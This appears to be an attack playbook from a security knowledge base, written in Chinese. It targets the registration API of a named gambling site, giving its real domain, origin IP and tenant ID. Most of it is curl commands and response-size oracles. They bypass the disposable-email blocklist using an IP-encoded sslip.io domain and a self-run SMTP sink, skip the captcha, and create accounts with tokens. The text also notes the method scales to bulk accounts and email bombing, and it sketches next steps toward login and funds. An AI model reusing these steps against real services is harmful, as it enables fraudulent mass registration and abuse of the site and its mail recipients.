# ═══ 目标形态：多租户博彩 SPA ═══
# 前端 Caddy 反代、服务端渲染 var CONFIG；后端统一 POST /api/v1/index.php，
# 用 form-urlencoded 的 module= 参数路由，响应恒 HTTP 200，包裹为
#   {"status":"SUCCESS|ERROR","data":...,"timestamp":...,"runTime":N}
# ⇒ 只能按「响应字节数 + 文案」分档，不要看状态码。
#
# 本条目覆盖同一网关上相互衔接的两层（本实例租户 merchantId=10967 / Rich001）：
#   A. EmailRegister=1 的租户，邮箱注册分支整体不含阿里云 captcha（发信闸门缺失）
#   B. 邮箱域校验 = 「一次性邮箱黑名单」的静态域名串匹配（无 MX 校验、无 SMTP 可达性校验）
#      ⇒ 用 IP 编码域 <PUBLIC_IP>.sslip.io（隐式 MX 指回自己）+ 自建 25/tcp SMTP sink，
#        真实收码并完成「发码 → 收真码 → register → 拿到 id+token」全闭环。
#
# 通用打法本体另见 kb#935（sslip.io 隐式 MX + SMTP sink，游客端点实例）；
# 本条是它在「多租户博彩注册网关」上的完整闭环实例。

# ── 前置条件 ───────────────────────────────────────────────────────────────
# - 零账号 / 零 Cookie / 零 token / 零 captchaOutput
# - 目标租户 EmailRegister=1（否则邮箱分支整体不存在，回 129B）
# - 一台 25/tcp 可从公网入站的主机（自有 VPS；云厂商常默认封 25，先外部 nc -v 自测）
# - 无需自有域名：<PUBLIC_IP>.sslip.io 天生带隐式 MX
# - 必须直连源站：curl --noproxy '*'（必要时 --resolve <host>:443:<origin_ip> + -H "Host:"）
#   走平台/企业代理会 TLS 中断或改写响应 → 全阴性假结论（本类目标最常见的失败原因）
# - 串行、单发间隔 ≥2.1s（发码是真实外发，不要压测）

BASE='https://<TARGET_HOST>/api/v1/index.php'
R='--noproxy "*" --resolve <TARGET_HOST>:443:<ORIGIN_IP> -H "Host: <TARGET_HOST>"'
# 本实例：<TARGET_HOST>=mrwin888.org，<ORIGIN_IP>=47.84.198.177，<MID>=10967
# 同族其它 EmailRegister=0 租户（可作反向对照）：1080 10006 10071 10085 10399 10838 11002 11004 50307

# ── 0) 找 EmailRegister=1 的租户（零 API 请求，读 SPA 首页内联 CONFIG）──────
curl -s --noproxy '*' --compressed "https://<TARGET_HOST>/?merchantId=<MID>" $R \
  | grep -o '"EmailRegister":[0-9]*'
# 判据：1 → 有邮箱注册分支；0/缺省 → 该租户只走短信
# 本实例：10967=1

# ── 1) 前置：sslip.io 隐式 MX 自证（零目标成本，先做）──────────────────────
dig +short MX <PUBLIC_IP>.sslip.io @8.8.8.8
# → 0 <PUBLIC_IP>.sslip.io.
# ⇒ <PUBLIC_IP>.sslip.io 天生就是一个「能收信、且几乎不在任何一次性邮箱名单里」的域。
#   本机起 25/tcp 最小 SMTP sink 即可收信（脚本可直接复用 kb#935 第 2 节的 smtpsink.py）。

# ── 2) 阳性对照（必做）：黑名单确实在生效，且是「黑名单」不是「白名单」──────
curl -s --noproxy '*' -X POST "$BASE" $R \
  --data "module=/users/getVerificationCode&merchantId=<MID>&email=qa<rand>@mailinator.com"
#   → 200 / 107B {"status":"ERROR","data":{"message":"Invalid Email."}}  runTime 40–51ms（快路径）
#   同类 107B：guerrillamail.com sharklasers.com discard.email discardmail.com generator.email
#              email-fake.com mailna.co mozej.com tempmail.lol temp-mail.io duckmail.sbs
#              fldubai.com yopmail.com 10minutemail.com dispostable.com
# 注意：没有这一步，后面的 86B 可能只是「端点本来就不做任何判断」，而不是绕过。

curl -s --noproxy '*' -X POST "$BASE" $R \
  --data "module=/users/getVerificationCode&merchantId=<MID>&email=qa<rand>@zzqx-unknown-<rand>.com"
#   → 200 / 86B SUCCESS ｜ 该域完全不存在、无 MX，物理上收不到信也照样放行
#   ⇒ 服务端不做 MX 存在性 / SMTP 可达性校验，纯粹域名串匹配。

# ── 3) 候选域放行：用 IP 编码域（弱证据：只证明进了发信队列）──────────────
EMAIL="zzqx$(rand)@<PUBLIC_IP>.sslip.io"
curl -s --noproxy '*' -X POST "$BASE" $R \
  --data "module=/users/getVerificationCode&merchantId=<MID>&email=$EMAIL"
#   → HTTP 200 / 86B
#   {"status":"SUCCESS","data":null,"timestamp":"...","runTime":133}
#   （对照：已知一次性域是 107B Invalid Email. / 该租户不支持邮箱注册是 129B）

# ── 4) 决定性判据：真码必须落到我方 SMTP sink（不是「队列收了」的假阳性）──
# 本机 25/tcp sink 收信后，.eml 里应看到类似：
#   X-Envelope-To: RCPT TO:<zzqx...@<PUBLIC_IP>.sslip.io>
#   From: <otp@p2as.com>
#   Subject: Verification Code
#   Your One-Time Password (OTP) for account verification is: 692581   (5 分钟有效)
grep -oE '[0-9]{6}' maildrop/mail_*.eml | tail -1
# 判据：收到目标发信方（如 otp@p2as.com，经 smtp.aliyun-inc.com 中转）发给我方 sslip.io 域的
#      6 位 OTP ⇒ 黑名单绕过成立（已越过「邮箱归属」这一身份前置门）。
# 拿不到信 ≠ 绕过失败，先按第 8 节排查（MX 是否正确、25 入站是否被云封、是否退信/延迟）。

# ── 5) 闭环：register 用真码建号并拿 token ───────────────────────────────
curl -s --noproxy '*' -X POST "$BASE" $R \
  --data "module=/users/register&merchantId=<MID>&email=$EMAIL&name=Qa<rand>&password=<SELF_SET_PW>&verificationCode=<OTP>"
# 期望：HTTP 200 / 380B
# {"status":"SUCCESS","data":{"merchant_id":"<MID>","type":"PUBLIC","username":"A<uid>",
#   "password":"<SELF_SET_PW>","name":"Qa<rand>","mobile":"A<uid>","referrer_id":null,
#   "code":"<invite_code>","setting":"{\"newRegister\":1}","id":<uid>,"token":"<REDACTED>"}}
# 判据：从 119B/121B（验证码层）跳到 SUCCESS、回执含真实自增 id 与 token ⇒ 账号载体到手。
# 注意：回执会把 name/mobile 都填成系统生成的 username，且 password 原样回显（见第 9 节）。

# ── 6) email 键优先于 mobile：可跳过 SMS 分支的 captcha 门 ────────────────
curl -s --noproxy '*' -X POST "$BASE" $R \
  --data "module=/users/getVerificationCode&merchantId=<MID>&mobile=<OWN_MSISDN>&email=qa-probe<rand>@example.com"
#   → 200 / 86B SUCCESS（服务端改走邮箱分支，未做 captcha）
curl -s --noproxy '*' -X POST "$BASE" $R \
  --data "module=/users/getVerificationCode&merchantId=<MID>&mobile=<OWN_MSISDN>"
#   → 200 / 109B {"status":"ERROR","data":{"message":"Invalid Captcha!"}}
#   ⇒ 带 email 即改走邮箱分支；SMS 分支自身 captcha 仍在位（别写成「短信免验证」）

# ── 7) 变形不可绕（但也不需要绕）─────────────────────────────────────────
#   MAILINATOR.COM / Mailinator.Com / mailinator.com.（尾点）/ anything.mailinator.com
#     → 全 107B：服务端 lower() 归一化 + 精确后缀匹配，大小写/尾点/子域都收敛到位
#   结论：难点不在绕过匹配，而在名单永远不全 —— 换任何冷门域或死域即放行。

# ── 8) 为什么「换冷门域」永远有效：黑名单库覆盖率快照分析（可迁移方法论）──
# 先怀疑「目标是不是只是用了某个旧快照」，再用历史回放证否/证实：
git log --reverse -S"21cn.com" -- disposable_email_blacklist.conf
#   → 最早引入 dc8fd86 2014-10-02（2018 那条只是文件改名，不是内容变更）
# 逐 984 个提交重建库状态 × 60 个一次性域实测：
#   → 任一历史时点的最高拦截率都是 57/60 = 95.0%，与 master 同分
#   ⇒ 排除「旧快照」解释：该库任何时点都漏 5%
# 偏差是双向的（说明目标是「该库 + 自维护增删」，不是单一来源）：
#   库内有而目标放行：21cn.com / inboxes.com / 24mail.chacuo.net
#   库外而目标拒绝：存在（故不能只凭「不在公开库里」推断一定放行，仍要实测）
# 本实例已知放行（86B）且可从库历史解释的域：
#   cock.li（2015-09-10 入库）/ airmail.cc（2016-04-05 入库）→ 现已在 master 中被移除
#   另有 dismail.de / iscard.email / iscardmail.com / pambog.com 直接放行
# ⇒ 这类控制的通病：名单是「静态串匹配 + 人工增删」，只比对域名字符串，
#   既不校验收件域 MX、也不校验 SMTP 可达性，控制面天然滞后于域名空间。

# ── 9) 回执分档速查（同族网关通用；HTTP 一律 200）──────────────────────────
#   86B   SUCCESS                              → 邮箱分支放行/发码成功（无 captcha）
#   107B  Invalid Email.                       → 该域在一次性邮箱黑名单内
#   109B  Invalid Captcha!                     → 走到阿里云 captcha 门（仅 SMS 分支）
#   119B  Invalid Verification Code            → 已进验证码校验层（邮箱分支成功标志）
#   121B  Incorrect Verification Code          → 同上，码不匹配
#   129B  Email registration is not supported. → 该租户 EmailRegister=0/空
#   380B  {"status":"SUCCESS", data:{id,token,...}} → 注册闭环成立
#   107B  Invalid Login.（login module）       → 见第 10 节边界

# ── 10) 失败时的常见原因 ──────────────────────────────────────────────────
#   1) 租户不对 → 129B；先用第 0 步 CONFIG oracle 筛 EmailRegister=1
#   2) 走了代理 → code=000 / 响应被改写 / 档位错乱；必须 --noproxy '*'
#   3) Host 与 SNI 不一致 → 落到 SPA HTML 或 404 而非 JSON；固定 --resolve + -H "Host:"
#   4) 拿一次性域做正控 → 107B 被误读成「整条链被封」；正控要用未收录域或死域
#   5) 发太快 → 回执抖动或触发风控；串行 ≥2.1s
#   6) sink 完全没收到 CONNECT → 25/tcp 入站被云厂商安全组封；放行 25 或换 VPS
#   7) MX 正确但无投递 → 发信方退信策略或投递延迟；等 1~5 分钟，换第二个地址再发
#   8) 把 86B 当成「邮件已投递进收件箱」→ 86B 只证明服务端受理并发起外发；
#      投递与否必须看自己的 sink（死域同样回 86B，这正是邮件轰炸成立的依据）

# ── 11) 边界与已知卡点（下一步唯一入口，别重打黑名单）────────────────────
# - 成立：邮箱归属门整条绕过 + 拿到 id + token（可批量，零成本、无需任何真实邮箱/临时邮箱服务）
# - 未闭环：module=/users/login 用 email+password 回 107B "Invalid Login."
#   注册回执把 name/mobile 都填成系统生成的 username（本实例 A<uid>）、password 原样回显
#   ⇒ 疑为该租户 email 登录分支不适用：改试 username=<A<uid>>+password，或走 mobile 登录
#   （1~2 发即可判定）
# - 未触达资金面：本条不等于伪造入金，需另找资金侧写入面

# ── 前端契约旁证（零请求，从 SPA app.js 原文取）──────────────────────────
#   <% if (parseInt(_.config('EmailRegister'))) { %>
#     <a class="btn regmethod warning" data-method="EmailRegister">Register Via Email</a>
#   <% } %>
#   register 视图 t.email? a() 分支：直接提交邮箱，不调 MainView.showCaptcha；
#   只有 SMS 分支才 showCaptcha 取 captchaOutput。
#   ⇒ 前后端一致：EmailRegister=1 时邮箱注册链路整体不含阿里云 captcha。
#
# ── 脱敏说明 ─────────────────────────────────────────────────────────────
# 正文中 <REDACTED> 处原为实测测试账号的会话 token / 自设口令，已按规范脱敏；
# 复现时自行生成新的随机账号与口令。